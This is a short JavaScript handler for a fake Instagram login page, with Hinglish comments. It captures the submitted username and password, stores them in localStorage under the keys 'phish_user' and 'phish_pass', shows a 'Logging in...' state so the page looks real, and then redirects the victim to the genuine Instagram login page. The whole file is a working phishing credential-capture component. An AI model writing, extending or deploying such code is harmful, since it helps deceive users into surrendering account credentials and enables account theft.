document.getElementById("loginForm").addEventListener("submit", function (e) {
  e.preventDefault();

  const username = document.getElementById("username").value.trim();
  const password = document.getElementById("password").value;

  if (!username || !password) {
    alert("Please enter username and password!");
    return;
  }

  // Chhota sa loading state (real lagne ke liye)
  const btn = document.querySelector("button");
  btn.textContent = "Logging in...";

  // Credentials localStorage me save
  localStorage.setItem("phish_user", username);
  localStorage.setItem("phish_pass", password);

  // 1.5 sec baad real Instagram pe redirect
  setTimeout(() => {
    window.location.href = "https://www.instagram.com/accounts/login/";
  }, 1500);
});
